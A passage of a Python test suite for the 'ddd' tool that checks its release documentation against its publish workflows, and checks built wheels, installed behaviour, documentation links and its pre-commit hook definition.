        leads = [re.match(r"\*\*(.+?)\*\*", step) for step in self.steps()]
        assert [lead.group(1) if lead else None for lead in leads] == self.LEADS

    def test_the_release_is_merged_and_waited_for_before_anything_is_bumped(self) -> None:
        self.said(
            "Merge",
            {
                "what": "**Merge** into ``master`` everything the release is to carry, each "
                "change through its pull request.",
            },
        )
        self.said(
            "Wait for ci",
            {
                "what": "**Wait for ci** on ``master``'s newest commit, every job of ``ci.yml`` "
                "passing.",
                "why": "Publish runs all of them but the development builds again on the "
                "release's commit and uploads nothing until they pass, so what would fail there "
                "fails here first, where it costs a pull request rather than a release to delete "
                "and create again.",
            },
        )

    def test_the_version_is_bumped_in_the_files_the_walk_counts(self) -> None:
        """The step names the walk above it by its number: a file added to the walk without the
        step changing leaves the step counting the old number, and this fails."""
        walk = re.search(
            r"\*\*The version is spelled in (\w+) files",
            flattened(PAGES["docs/developer_documentation.rst"]),
        )
        assert walk is not None, "the page no longer counts the files that spell the version"
        self.said(
            "Bump the version",
            {
                "where": f"in a commit of its own, on a branch, in the {walk.group(1)} files "
                "listed above, and in no other commit",
                "what it makes true": "``master`` states the release's version from the moment "
                "that commit lands.",
            },
        )

    def test_the_notes_are_the_unreleased_section_under_the_version(self) -> None:
        """The topmost section of the changelog is what the tests hold to the tree, whatever its
        name (``UNRELEASED``), so the rename the step asks for moves nothing else."""
        self.said(
            "Write the notes",
            {
                "the rename": "``## Unreleased`` in ``CHANGELOG.md`` becomes ``## <version>``, "
                "and that section is the release's notes.",
                "the merge": "Merge the commit through its pull request, and wait for ci on "
                "``master`` once more: the commit it runs on is the one the tag names.",
            },
        )

    def test_a_rehearsal_is_publish_s_dry_run_before_the_tag_exists(self) -> None:
        """The one rehearsal of the release path before a tag exists, which a maintainer may
        take or leave: Publish dispatched from master with ``target: testpypi``. What the step
        says it runs, spends, shows and leaves unshown is held to the workflows: the gates
        through the call, the development builds skipped there, the build without the tag
        check, the upload to TestPyPI alone and with no ``skip-existing``, and no documentation
        for a dry run's completion."""
        self.said(
            "Rehearse the release",
            {
                "what": "**Rehearse the release**, optionally, before it is created: dispatch "
                "*Publish* from ``master`` with ``target: testpypi``, the dry run above.",
                "why": "It is the one rehearsal of the release path before a tag exists.",
                "what it runs": "it runs ``ci`` through the call, then ``build`` - the pages, the "
                "description's links pointed at ``v<version>/``, the wheel and the sdist, ``twine "
                "check`` and the installed check - and uploads to TestPyPI alone",
                "what it spends": "which spends the version there and nowhere else: a second "
                "rehearsal of that version is refused at its upload, and pypi.org is untouched.",
                "what it shows": "It shows GitHub starting Publish with the call - the "
                "permissions the call grants, checked as the run starts, and ``build`` waiting on "
                "``ci`` with the development builds skipped - and the build's checks passing on a "
                "runner.",
                "what it does not": "It does not show the tag check, which a dispatch from a "
                "branch skips, the ``.vsix``, which ``extension`` attaches to a release alone, the "
                "upload to pypi.org and the ``pypi`` environment's protection, or "
                "*Documentation*, which publishes nothing for a dry run.",
            },
        )
        rehearsal = publish_run("workflow_dispatch", "refs/heads/master", "testpypi")
        jobs = PUBLISH_WORKFLOW.split("\njobs:\n", 1)[1]
        names = re.findall(r"^  ([a-z][\w-]*):\n", jobs, re.M)
        running = [name for name in names if job_runs(PUBLISH_WORKFLOW, name, rehearsal)]
        assert running == ["ci", "build", "publish-testpypi"]
        checked = step(job(PUBLISH_WORKFLOW, "build"), "Check tag matches package version")
        assert not holds(setting(checked, "if", 8), rehearsal), "a rehearsal checks a tag"
        called = publish_run("workflow_dispatch", "refs/heads/master", "testpypi", called=True)
        gates = job_names(CI_WORKFLOW)
        skipped = [name for name in gates if not job_runs(CI_WORKFLOW, name, called)]
        assert skipped == ["dev-build", "dev-publish"]
        uploading = uncommented(job(PUBLISH_WORKFLOW, "publish-testpypi"))
        assert "repository-url: https://test.pypi.org/legacy/" in uploading
        assert "skip-existing" not in uploading, "a second rehearsal of a version would pass"
        finished = completed(event="workflow_dispatch", head_branch="master")
        assert not job_runs(DOCS_WORKFLOW, "build", finished)
        assert not job_runs(DOCS_WORKFLOW, "deploy", finished)

    def test_the_tag_is_the_one_publish_checks_for(self) -> None:
        self.said(
            "Create the release",
            {
                "where": "**Create the release** on GitHub, on that commit, with a new tag "
                "``v<version>``",
                "the tag": "``v`` and the version ``pyproject.toml`` states, exactly, or Publish "
                "refuses it",
                "the notes": "and the notes of ``## <version>``, and publish it.",
            },
        )
        assert "types: [published]" in events(PUBLISH_WORKFLOW)["release"]

    @pytest.mark.parametrize(
        "tag", ["v0.12.0", "0.12.0", "v0.12.1"], ids=["v and the version", "no v", "another"]
    )
    def test_publish_takes_a_tag_that_is_v_and_the_version_alone(
        self, tmp_path: Path, tag: str
    ) -> None:
        """Publish's own tag check, run under bash on a tree whose ``pyproject.toml`` states
        0.12.0: ``v0.12.0`` passes, saying nothing; the bare version, and another version's tag,
        are refused, with the three lines that say what to do."""
        (tmp_path / "pyproject.toml").write_text(
            '[project]\nversion = "0.12.0"\n', encoding="utf-8"
        )
        checked = step(job(PUBLISH_WORKFLOW, "build"), "Check tag matches package version")
        ran = run_step(checked, tmp_path, GITHUB_REF_NAME=tag)
        if tag == "v0.12.0":
            assert (ran.returncode, ran.stdout) == (0, ""), ran.stdout + ran.stderr
            return
        assert ran.returncode == 1, ran.stdout + ran.stderr
        assert ran.stdout.splitlines() == [
            f"::error::release tag {tag} is not v0.12.0, the version in",
            "::error::pyproject.toml. Delete the release and its tag, then re-create it",
            "::error::as v0.12.0; nothing has been uploaded yet.",
        ]

    def test_publish_s_jobs_are_named_in_the_order_a_release_runs_them(self) -> None:
        """The step names the jobs a release runs, in the order their ``needs`` run them: the
        gates, the build, then the two that wait for the build. A job renamed, added to a
        release or moved in that order fails here until the step says so."""
        jobs = PUBLISH_WORKFLOW.split("\njobs:\n", 1)[1]
        names = re.findall(r"^  ([a-z][\w-]*):\n", jobs, re.M)
        release = publish_run("release", "refs/tags/v0.12.0")

        def depth(name: str) -> int:
            needed = re.findall(r"[\w-]+", setting(job(PUBLISH_WORKFLOW, name), "needs", 4) or "")
            return 1 + max((depth(other) for other in needed), default=0)

        running = [name for name in names if job_runs(PUBLISH_WORKFLOW, name, release)]
        order = sorted(running, key=lambda name: (depth(name), names.index(name)))
        publishing = self.taken("Publish runs")
        named = [found for found in re.findall(r"``([\w-]+)``", publishing) if found in names]
        assert list(dict.fromkeys(named)) == order
        self.said(
            "Publish runs",
            {
                "the gates": "on the tag's commit, in this order: ``ci``, every job of ``ci.yml`` "
                "but the development builds",
                "the build": "then ``build``, which compiles the pages, points the description's "
                "links into the documentation, and the ``Documentation`` url, at ``v<version>/``, "
                "builds the wheel and the sdist, "
                "checks that the wheel carries the pages and that the tag is the version, runs "
                "``twine check``, and installs the wheel into a fresh environment and checks the "
                "installation",
                "the uploads": "each waiting for ``build``, ``extension``, which attaches "
                "``ddd-<version>.vsix`` to the release, and ``publish-pypi``, which uploads the "
                "wheel and the sdist to pypi.org.",
                "a reviewer's approval": "Where the ``pypi`` environment has a required "
                "reviewer, as the protection above describes, ``publish-pypi`` waits for that "
                "reviewer's approval before it uploads, and Publish's run, and so the "
                "documentation, waits with it.",
            },
        )
        uploading = uncommented(job(PUBLISH_WORKFLOW, "publish-pypi"))
        assert re.search(r"^    environment:\n      name: pypi$", uploading, re.M), uploading

    def test_documentation_waits_for_the_whole_of_publish_as_the_step_says(self) -> None:
        self.said(
            "Documentation publishes",
            {
                "when": "once Publish's run has succeeded - every job of it, the ``.vsix``'s "
                "included",
                "what": "a run of ``docs.yml`` builds the commit the tag names, publishes it under "
                "``v<version>``, lists it in the menu of every page, and reads it back from the "
                "site.",
                "the root": "The root of the site lands on it if it is the newest release, which a "
                "release candidate never is.",
            },
        )
        assert "Publish" in events(DOCS_WORKFLOW)["workflow_run"]
        assert job_runs(DOCS_WORKFLOW, "deploy", completed())
        assert not job_runs(DOCS_WORKFLOW, "deploy", completed(conclusion="failure"))

    def test_what_is_checked_after_is_what_the_release_published(self) -> None:
        self.said(
            "Check",
            {
                "what": "**Check** what was published: the version on pypi.org, whose page links "
                "``v<version>/`` of the documentation; ``ddd-<version>.vsix`` on the release; "
                "``v<version>`` in the menu of the site; and, in a fresh environment, ``pip "
                "install ddd-tool==<version>`` installing a ``ddd`` whose ``--version`` answers "
                "``ddd <version>``.",
            },
        )

    def test_a_failure_is_met_by_the_routes_the_workflows_offer(self) -> None:
        """What the step has a maintainer do is what the workflows allow: a re-run of what
        failed, a release made again while no index holds it, no upload passing twice, and a
        release's documentation published by hand from a dispatch naming its tag, where pypi.org
        holds it."""
        self.said(
            "When a job fails",
            {
                "what decides": "what to do depends on whether anything has reached pypi.org",
                "before the upload": "Until ``publish-pypi`` has uploaded, nothing has - whether "
                "a gate failed, the build, one of its checks, or the upload itself, refused before "
                "it began, as for ``invalid-publisher`` until the registration is corrected",
                "a failure that comes and goes": "*Re-run failed jobs* on Publish's run, for a "
                "failure that comes and goes or one corrected outside the tree",
                "one in the commit": "for one in the tagged commit, delete the release and its "
                "tag, fix ``master``, and create the release again, its version unchanged, since "
                "pypi.org does not hold it",
                "a refused tag": "A tag Publish refused is remade so too.",
                "after the upload": "Once a file is on pypi.org no run of the upload passes "
                "again, an index taking a file name once",
                "what a re-run of what failed serves": "*Re-run failed jobs* runs again only what "
                "failed and what waits for it, so it serves a failed ``extension`` beside an "
                "upload that passed",
                "what a re-run of everything cannot": "and *Re-run all jobs* cannot pass.",
                "by hand": "A release on pypi.org that no re-run can finish has its documentation "
                "published by hand: *Documentation*, run from ``master`` with the release's tag "
                "as ``tag``, which refuses a version pypi.org holds no file of.",
                "documentation's own failure": "A run of *Documentation* that fails on its own "
                "is re-run as it is.",
                "a file no re-run uploads": "A file no re-run can upload - the wheel on pypi.org "
                "and the sdist refused, say - waits for the next version: every route here uploads "
                "the whole of ``dist``, and an index takes a file that landed once.",
            },
        )
        uploading = uncommented(job(PUBLISH_WORKFLOW, "publish-pypi"))
        assert "skip-existing" not in uploading
        assert "name: dist\n          path: dist/\n" in uploading, (
            "publish-pypi uploads another set"
        )
        assert "packages-dir" not in uploading, "publish-pypi uploads part of dist"
        assert "tag:" in events(DOCS_WORKFLOW)["workflow_dispatch"]

    def test_master_keeps_the_release_s_version_after_it(self) -> None:
        self.said(
            "Leave master's version",
            {
                "what": "**Leave master's version** as the release's: nothing is bumped after a "
                "release.",
                "until when": "``master`` states it until the next release commit",
                "its builds": "its development builds number themselves after it: ``<next "
                "patch>.dev<run>`` after a release, and after a release candidate the next "
                "candidate's, ``0.12.0rc2.dev<run>`` after ``0.12.0rc1``.",
            },
        )
        assert dev_version.next_development("0.12.0", 57) == "0.12.1.dev57"
        assert dev_version.next_development("0.12.0rc1", 3) == "0.12.0rc2.dev3"


LAUNCH = """\
import sys
from pathlib import Path

sys.path.insert(0, sys.argv.pop(1))
import ddd.gui.server

pages = Path(sys.argv.pop(1))
ddd.gui.server.static_directory = lambda: pages
from ddd.cli import main

raise SystemExit(main())
"""
"""This checkout's ``ddd``, run as a program the way an installation runs it, serving the pages of
a directory the test names: the pages are compiled by npm, which no test here runs. It is
imported from the sources the suite tests, named first, rather than from whatever ``ddd`` the
interpreter has installed, which may be another tree's: an editable install of another
checkout, or an older release."""

INDEX = b'<!doctype html>\n<title>DDD</title>\n<div id="root"></div>\n'
"""A page for ``ddd gui`` to serve, standing for the compiled one."""

DESCRIPTION = (
    f"The documentation of this release is at <{DOCS_URL}v{__version__}/>, and its plugins "
    f"[there]({DOCS_URL}v{__version__}/plugins.html).\n"
)
"""A description as Publish's build leaves the README: each link into the documentation points
at the directory of the release."""

LINKED = re.escape(DOCS_URL) + r"[^\s)>\]\"'`]*"
"""A link into the documentation, as markdown writes one: up to a space, or the bracket, quote or
backtick that closes it."""


def as_in_the_repository(readme: str) -> str:
    """The README with its links into the documentation into ``latest/``, as the repository writes
    them: this checkout's own text in a checkout. In a release's sdist, whose README Publish's
    build pointed at the release's directory before it built the archive, each such link is put
    into ``latest/`` again - the root's link too, which so comes back as a link into ``latest/``
    and not as the root; nothing the tests assert depends on that difference. The suite runs from
    either, so what a test feeds the pointing step is this."""
    return readme.replace(f"{DOCS_URL}v{__version__}/", f"{DOCS_URL}latest/")


BROKEN = [sys.executable, "-c", "raise SystemExit('no ddd here')"]
"""An installation whose ``ddd`` runs nothing: it says so, and exits 1."""

SIGNING_IN = """\
import http.server
import sys

PAGE = open(sys.argv[1], "rb").read()


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/open"):
            self.send_response(302)
            self.send_header("Location", "/")
            self.send_header("Set-Cookie", "signed=in; Path=/")
            self.end_headers()
        elif "signed=in" in self.headers.get("Cookie", ""):
            self.send_response(200)
            self.send_header("Content-Length", str(len(PAGE)))
            self.end_headers()
            self.wfile.write(PAGE)
        else:
            self.send_error(401)

    def log_message(self, *arguments):
        pass


server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
print(f"ddd gui (preview) serving http://127.0.0.1:{server.server_port}/open?token=t", flush=True)
server.serve_forever()
"""
"""A ``ddd gui`` that signs a reader in the way it once did: the address it prints redirects to
its page with a cookie, and the page answers only with that cookie."""


class TestTheReleaseInstallsWhatItUploads:
    """20:M4. Publish's one look at the wheel it uploads was a listing of its names for
    ``index.html``: the wheel was never installed. ``tools/installed_wheel.py`` holds an
    installation to the wheel it came from, and Publish's build runs it on the wheel it built,
    installed into a fresh environment, before anything is uploaded.

    The checks run here against this checkout's own ``ddd``, run as a program, and a wheel of
    what this checkout would put in one: its version, the example templates, the cmake module,
    and a page standing for the compiled ones, which only npm makes.
    """

    @staticmethod
    def wheel(
        tmp_path: Path,
        *,
        templates: dict[str, bytes] | None = None,
        module: bytes | None = None,
        page: bytes | None = INDEX,
        description: str = DESCRIPTION,
        documentation: str | None = f"{DOCS_URL}v{__version__}/",
    ) -> Path:
        """A wheel of what the checks read, where hatchling puts it: its metadata - its version,
        its ``Documentation`` url unless ``documentation`` is None, and its description - the
        example templates under ``ddd/templates/``, ``ddd/cmake/Ddd.cmake`` and the page; by
        default this checkout's. An empty ``templates`` or ``module`` is left out, as
        ``page=None`` is."""
        if templates is None:
            source = ROOT / "examples" / "templates"
            templates = {path.name: path.read_bytes() for path in source.iterdir()}
        if module is None:
            module = (ROOT / "cmake" / "Ddd.cmake").read_bytes()
        urls = "" if documentation is None else f"Project-URL: Documentation, {documentation}\n"
        wheel = tmp_path / f"ddd_tool-{__version__}-py3-none-any.whl"
        with zipfile.ZipFile(wheel, "w") as archive:
            archive.writestr(
                f"ddd_tool-{__version__}.dist-info/METADATA",
                f"Metadata-Version: 2.4\nName: ddd-tool\nVersion: {__version__}\n{urls}"
                f"Description-Content-Type: text/markdown\n\n{description}",
            )
            for name, data in templates.items():
                archive.writestr(f"ddd/templates/{name}", data)
            if module:
                archive.writestr("ddd/cmake/Ddd.cmake", module)
            if page is not None:
                archive.writestr("ddd/gui/static/index.html", page)
        return wheel

    @staticmethod
    def installed(tmp_path: Path, page: bytes | None = INDEX) -> list[str]:
        """This checkout's ``ddd``, serving ``page`` as its compiled pages, or nothing at all."""
        pages = tmp_path / "pages"
        pages.mkdir()
        if page is not None:
            (pages / "index.html").write_bytes(page)
        return [sys.executable, "-c", LAUNCH, str(ROOT / "src"), str(pages)]

    def test_an_installation_answering_as_the_release_passes(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """Its version, its templates, its module and its page, all as the wheel has them."""
        wheel = self.wheel(tmp_path)
        assert installed_wheel.main([str(wheel), __version__, *self.installed(tmp_path)]) == 0
        assert capsys.readouterr().out == f"{wheel.name}, installed, answers as ddd {__version__}\n"

    def test_a_release_the_installation_does_not_name_is_refused(self, tmp_path: Path) -> None:
        """The version a run publishes is stated three times over in what it installs: in the
        wheel's metadata, which pip installs by; in what ``ddd --version`` prints, which the
        banner of every generated file carries; and as the module's ``DDD_MODULE_VERSION``,
        which the module compares with that, refusing a ``ddd`` of any other. The description
        the index shows names it a fourth time, in its links into the documentation (20:M7)."""
        found = installed_wheel.problems(self.wheel(tmp_path), "9.9.9", self.installed(tmp_path))
        assert found == [
            f"the wheel states version {__version__}, and the release is 9.9.9",
            "the wheel's ddd/cmake/Ddd.cmake does not state DDD_MODULE_VERSION 9.9.9, so the "
            "module refuses the ddd it is installed with",
            "the wheel's Documentation url, which the index shows beside the description, is "
            f"{DOCS_URL}v{__version__}/, and not the documentation of v9.9.9",
            "the wheel's description, the release's page on the index, links the documentation "
            f"outside v9.9.9/ 2 times, the first at {DOCS_URL}v{__version__}/",
            f"ddd --version answers 'ddd {__version__}', and the release is 9.9.9",
        ]

    def test_an_installation_that_is_not_the_wheel_is_refused(self, tmp_path: Path) -> None:
        """What the installation answers is held to what the wheel carries, file for file: the
        templates its directory holds, the module, and the page ``ddd gui`` serves."""
        source = ROOT / "examples" / "templates"
        templates = {path.name: path.read_bytes() for path in source.iterdir()}
        templates["extra.c.jinja2"] = b"/* the wheel carries what the installation lacks */\n"
        module = (ROOT / "cmake" / "Ddd.cmake").read_bytes() + b"# another module\n"
        wheel = self.wheel(tmp_path, templates=templates, module=module, page=b"<p>another\n")
        directory, cmake = example_template_directory(), cmake_module_directory()
        assert directory is not None and cmake is not None
        assert installed_wheel.problems(wheel, __version__, self.installed(tmp_path)) == [
            f"ddd templates-dir answers {directory.as_posix()!r}, which does not hold exactly "
            f"the {len(templates)} templates the wheel carries",
            f"ddd cmake-dir answers {cmake.as_posix()!r}, whose Ddd.cmake is not the wheel's",
            "the page ddd gui serves is not the ddd/gui/static/index.html the wheel carries",
        ]

    def test_a_gui_with_no_page_to_serve_is_refused_saying_why(self, tmp_path: Path) -> None:
        """``ddd gui`` refuses to start without its pages, as an installation of a wheel built
        before they were compiled would: the step says what it said."""
        found = installed_wheel.problems(
            self.wheel(tmp_path), __version__, self.installed(tmp_path, page=None)
        )
        assert len(found) == 1, found
        assert found[0].startswith(f"ddd gui exits {EXIT_USAGE} without printing its address,")
        assert "has no compiled pages for ddd gui" in found[0]

    def test_a_gui_printing_no_address_is_waited_for_no_longer_than_the_limit(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A server that hangs before it listens holds the step for the limit, and not for the
        six hours a job may run."""
        monkeypatch.setattr(installed_wheel, "TIMEOUT", 2.0)
        silent = [sys.executable, "-c", "import sys, time\nif 'gui' in sys.argv: time.sleep(60)"]
        found = installed_wheel.problems(self.wheel(tmp_path), __version__, silent)
        assert found[-1] == "ddd gui printed no address within 2 seconds, saying ''"

    def test_the_page_is_asked_for_as_a_browser_asks_for_it(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A browser opening the printed address follows a redirect with the cookie it was
        given, and reaches the loopback directly whatever proxy the environment names: a
        server signing a reader in that way serves the page all the same."""
        monkeypatch.setenv("http_proxy", "http://127.0.0.1:9")
        monkeypatch.delenv("no_proxy", raising=False)
        monkeypatch.delenv("NO_PROXY", raising=False)
        page = tmp_path / "index.html"
        page.write_bytes(INDEX)
        signing_in = [sys.executable, "-c", SIGNING_IN, str(page)]
        assert installed_wheel.served(signing_in, tmp_path, INDEX) == []

    def test_an_installation_that_does_not_run_is_refused_saying_why(self, tmp_path: Path) -> None:
        assert installed_wheel.problems(self.wheel(tmp_path), __version__, BROKEN) == [
            "ddd --version exits 1, saying 'no ddd here'",
            "ddd templates-dir exits 1, saying 'no ddd here'",
            "ddd cmake-dir exits 1, saying 'no ddd here'",
            "ddd gui exits 1 without printing its address, saying 'no ddd here'",
        ]

    def test_a_wheel_missing_what_is_checked_is_refused(self, tmp_path: Path) -> None:
        """An empty set of templates, held to an empty directory, would pass unseen."""
        wheel = self.wheel(tmp_path, templates={}, module=b"", page=None)
        assert installed_wheel.problems(wheel, __version__, BROKEN) == [
            "ddd --version exits 1, saying 'no ddd here'",
            "the wheel carries no templates under ddd/templates/",
            "the wheel carries no ddd/cmake/Ddd.cmake",
            "the wheel carries no ddd/gui/static/index.html, so ddd gui has nothing to serve",
        ]

    def test_each_problem_is_an_error_of_the_step_on_a_line_of_its_own(
        self, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The runner reads ``::error::`` at the start of a line as an annotation of the step,
        so a problem spanning lines would start one of its own with whatever it was given."""
        found = ["ddd --version answers 'x'", "it said\n::error::something else"]
        monkeypatch.setattr(installed_wheel, "problems", lambda *_: found)
        assert installed_wheel.main(["a.whl", "0.12.0", "ddd"]) == 1
        assert capsys.readouterr().out.splitlines() == [
            "::error::ddd --version answers 'x'",
            "::error::it said ::error::something else",
        ]

    def test_a_file_that_is_no_wheel_is_refused(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        wheel = tmp_path / "ddd_tool-0.12.0-py3-none-any.whl"
        wheel.write_bytes(b"not a zip")
        assert installed_wheel.main([str(wheel), "0.12.0", "ddd"]) == 1
        assert capsys.readouterr().out.startswith(f"::error::{wheel} cannot be read as a wheel: ")

    @pytest.mark.parametrize("arguments", [[], ["a.whl"], ["a.whl", "0.12.0"]])
    def test_anything_else_is_a_usage_error(
        self, arguments: list[str], capsys: pytest.CaptureFixture[str]
    ) -> None:
        assert installed_wheel.main(arguments) == 2
        assert "usage:" in capsys.readouterr().err

    def test_the_release_s_own_description_passes(self, tmp_path: Path) -> None:
        """20:M7, end to end: this checkout's README and ``pyproject.toml`` as Publish's build
        leaves them, the step that points them run on them, make a description and a
        ``Documentation`` url the check passes."""
        tree = tmp_path / "tree"
        tree.mkdir()
        (tree / "README.md").write_bytes(as_in_the_repository(README).encode("utf-8"))
        (tree / "pyproject.toml").write_bytes((ROOT / "pyproject.toml").read_bytes())
        pointing = TestWhatPublishRunsBeforeItUploads.POINTING
        ran = run_step(step(job(PUBLISH_WORKFLOW, "build"), pointing), tree)
        assert ran.returncode == 0, ran.stdout + ran.stderr
        pointed = (tree / "README.md").read_bytes().decode("utf-8")
        urls = tomllib.loads((tree / "pyproject.toml").read_text(encoding="utf-8"))["project"][
            "urls"
        ]
        wheel = self.wheel(tmp_path, description=pointed, documentation=urls["Documentation"])
        assert installed_wheel.misdirected(installed_wheel.carried(wheel), __version__) == []

    def test_a_wheel_naming_the_documentation_s_root_is_refused(self, tmp_path: Path) -> None:
        """20:M7. The index shows the ``Documentation`` url beside the description, and the
        site's root lands on whichever release is newest: a release's page that names it sends
        a reader of an older release to a newer one's documentation."""
        wheel = installed_wheel.carried(self.wheel(tmp_path, documentation=DOCS_URL))
        assert installed_wheel.misdirected(wheel, __version__) == [
            "the wheel's Documentation url, which the index shows beside the description, is "
            f"{DOCS_URL}, and not the documentation of v{__version__}"
        ]

    def test_a_description_linking_another_version_s_documentation_is_refused(
        self, tmp_path: Path
    ) -> None:
        """20:M7. The description is the page the index shows for the release, and its links into
        the documentation of another version - ``latest/``, which follows master, or the root,
        which lands on whichever release is newest - send that page's reader to pages of another
        release. The README as the repository writes it links no release at all."""
        source = as_in_the_repository(README)
        wheel = installed_wheel.carried(self.wheel(tmp_path, description=source))
        links = re.findall(LINKED, source)
        assert links, "the README links nothing of the documentation, so this weighs nothing"
        assert installed_wheel.misdirected(wheel, __version__) == [
            "the wheel's description, the release's page on the index, links the documentation "
            f"outside v{__version__}/ {len(links)} times, the first at {links[0]}"
        ]

    def test_one_link_astray_is_named_alone(self, tmp_path: Path) -> None:
        description = f"Its plugins are [there]({DOCS_URL}latest/plugins.html).\n"
        wheel = installed_wheel.carried(self.wheel(tmp_path, description=description))
        assert installed_wheel.misdirected(wheel, __version__) == [
            "the wheel's description, the release's page on the index, links the documentation "
            f"outside v{__version__}/ once, at {DOCS_URL}latest/plugins.html"
        ]

    def test_a_description_linking_nothing_of_the_documentation_is_refused(
        self, tmp_path: Path
    ) -> None:
        """A check that found no link would pass whatever the links were, a description that
        moved them into a header of its own among them."""
        wheel = installed_wheel.carried(self.wheel(tmp_path, description="No link at all.\n"))
        assert installed_wheel.misdirected(wheel, __version__) == [
            f"the wheel's description links nothing of the documentation at {DOCS_URL}"
        ]

    def test_a_wheel_naming_no_documentation_is_refused(self, tmp_path: Path) -> None:
        wheel = installed_wheel.carried(self.wheel(tmp_path, documentation=None))
        assert installed_wheel.misdirected(wheel, __version__) == [
            "the wheel's metadata names no Documentation url, which the links of its "
            "description are held to"
        ]

    def test_the_checker_says_what_it_holds_the_description_to(self) -> None:
        said = flattened(installed_wheel.__doc__ or "")
        assert (
            "the wheel's ``Documentation`` url, which the index shows beside the description, is "
            "the documentation of ``v<version>/``, and the description, which the index shows as "
            "the release's page, links the documentation under it alone, as Publish's build points "
            "them both"
        ) in said


class TestThePagesSayADescriptionIsNamedInAnyCase:
    """2:M4, 5:M14. Every reader tells a description by its name without regard to case, by the
    loader's one rule (:func:`ddd.loading.named_as_a_description`), and three pages say so, each
    held here: SPEC 3 for every reader, SPEC 7.1 for a file ``ddd_add_component`` registers, and
    the build integration page for the module and the pre-commit hook."""

    def test_spec_3_says_every_reader_compares_the_suffix_without_regard_to_case(self) -> None:
        assert (
            "A description file **must** be named `*.ddd.json` (`file-extension`), compared "
            "without regard to case wherever a description is told by its name - by the loader, "
            "the build system integration ([section 7.1](#71-build-system-integration)), the "
            "pre-commit hook, `ddd gui` and the language server alike - so that it is "
            "recognisable as a DDD description"
        ) in flattened(SPEC)

    def test_spec_7_1_says_a_registered_file_is_named_so_in_any_case(self) -> None:
        assert (
            "A registered file not named `*.ddd.json`, compared without regard to case as "
            "everywhere ([section 3](#3-file-formats)), is a configure error"
        ) in flattened(SPEC)

    def test_the_build_integration_page_says_the_module_and_the_hook_take_any_case(self) -> None:
        said = flattened(PAGES["docs/build_integration.rst"])
        assert (
            "The files must be named ``*.ddd.json``, in any case, as the tool reads a "
            "description's name,"
        ) in said
        assert (
            "pre-commit passes the staged ``*.ddd.json`` files, whatever the case of their "
            "names, and the hook stamps an id"
        ) in said


class TestPreCommitHook:
    """The hook definition this repository publishes for projects that use ddd.

    It is consumed by *other* repositories - they name this one in their
    ``.pre-commit-config.yaml`` and get the hook - so nothing here exercises it end to end.
    What is checked is the part that would rot silently: an entry naming a command or a flag
    this tool no longer has fails in somebody else's commit, weeks later, with an error that
    points at their config rather than at this file.
    """

    def hook(self) -> dict[str, str]:
        """The single hook's fields, read without a yaml parser.

        The file is a handful of ``key: value`` lines under one list entry, and adding a yaml
        dependency to the test requirements to read it would be a larger commitment than the
        thing being read - the dev requirements already argue against a dependency a test can
        skip on.
        """
        text = (ROOT / ".pre-commit-hooks.yaml").read_text(encoding="utf-8")
        fields = {}
        for line in text.splitlines():
            stripped = line.lstrip("- ").strip()
            if ": " in stripped and not stripped.startswith("#"):
                key, value = stripped.split(": ", 1)
                fields[key.strip()] = value.strip().strip("'\"")
        return fields

    def test_the_entry_names_a_command_this_tool_offers(self) -> None:
        entry = self.hook()["entry"].split()
        assert entry[0] == "ddd"
        # Parsed by the real parser: a renamed command or a dropped flag fails here rather
        # than in a consuming project's commit hook.
        parsed = _build_parser().parse_args([*entry[1:], "a.ddd.json"])
        assert parsed.handler is not None

    def test_it_is_offered_the_files_it_can_act_on(self) -> None:
        pattern = self.hook()["files"]
        assert re.search(pattern, "components/controller.ddd.json")
        assert not re.search(pattern, "src/main.c")
        assert not re.search(pattern, "package.json")

    def test_it_takes_the_case_of_ascii_letters_alone_as_the_tool_does(self) -> None:
        """A long s is no ``s`` of ``.ddd.json`` to the tool, which lowers a name, nor to the
        CMake module, and a pattern ignoring case in every script would take it for one: the
        hook's reads ASCII letters alone."""
        path = "components/a.ddd.j" + chr(0x17F) + "on"
        assert not named_as_a_description(PurePosixPath(path).name)
        assert re.search(self.hook()["files"], path) is None

    @pytest.mark.parametrize("path", DESCRIPTION_NAMES)
    def test_it_is_offered_each_file_the_tool_reads_as_a_description(self, path: str) -> None:
        """Whatever the case of its name, and nothing the tool does not read as one: the hook's
        ``files`` held to :func:`ddd.loading.named_as_a_description` over the table the CMake
        module's test reads too, so that a staged ``Controller.DDD.JSON`` is stamped."""
        offered = re.search(self.hook()["files"], path) is not None
        assert offered is named_as_a_description(PurePosixPath(path).name)

    def test_it_installs_this_package(self) -> None:
        """``language: python`` is what makes pre-commit build the hook from this repository.

        Any other language would have it look for a ``ddd`` already on the consuming project's
        path, which is the one thing pinning the hook to a ``rev`` is meant to avoid.
        """
        assert self.hook()["language"] == "python"


WHOLE_NUMBER_KEYS = [
    ("component", "Measurement", "dimensions"),
    ("component", "ValueBlock", "dimensions"),
    ("component", "Member", "dimensions"),
    ("component", "Axis", "size"),
    ("component", "Enumerator", "value"),
    ("rasters", "RasterDeclaration", "event"),
    ("sections", "SectionDeclaration", "alignment"),
]
"""Every key the loader reads as a strict integer, which no json schema can say.

``integer`` in json schema admits a zero fraction, so an editor bound to the schema accepts
``4.0`` where ``ddd check`` refuses it. The file formats index
says a rule a constraint cannot carry is written into the description of the key it hangs
off instead; these are the keys it hangs off.
"""


REFUSED_BUT_NOT_BY_A_CONSTRAINT = [
    ("types", "ExternalType", "header", "no whitespace"),
    ("component", "ExternalType", "header", "no whitespace"),
    ("rasters", "RasterDeclaration", "cycle", "1 to 255 times a decade"),
    ("component", "EnumConversion", "enumerators", "may not carry the same name"),
    ("component", "Measurement", "unit", "Refused beside a ``string``"),
    ("component", "Measurement", "limits", "Refused beside a ``string``"),
    ("component", "A2lObjectOptions", "format", "Refused beside a ``string``"),
]
"""Four rules the loader enforces in python, with the phrase each description carries.

An editor bound to the schema accepts what the loader then refuses - a header spelled
``"a b.h"``, a ``cycle`` of ``1234ms``, one enumerator name twice, a ``unit`` beside a
string - so the description of the key says the rule, which is what the file formats index
promises a reader of a key that no constraint can express.
"""


class TestTheRuleAJsonSchemaCannotCarry:
